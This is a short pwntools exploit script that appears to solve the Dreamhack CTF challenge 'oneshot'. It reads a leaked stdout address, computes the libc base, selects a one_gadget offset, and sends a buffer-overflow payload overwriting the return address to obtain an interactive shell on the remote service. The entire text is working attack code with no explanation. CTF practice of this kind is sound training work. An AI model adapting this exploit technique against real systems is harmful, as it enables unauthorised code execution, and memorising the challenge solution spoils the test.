from pwn import *

p = remote("host3.dreamhack.games",21337)

e = ELF("./oneshot", checksec = False)
libc = ELF("./libc.so.6", checksec = False)

p.recvuntil(b"stdout: ")
stdout_addr = int(p.recvline(),16)

stdout_offset = libc.symbols["_IO_2_1_stdout_"]
libc_base = stdout_addr - stdout_offset

og=[0x45216, 0x4526a, 0xf02a4, 0xf1147]
og = og[0]+ libc_base

payload = b"\x00" * 0x20
payload += b"a" * 8
payload += p64(og)[:6]

p.sendafter(b"MSG: ",payload)

p.interactive()
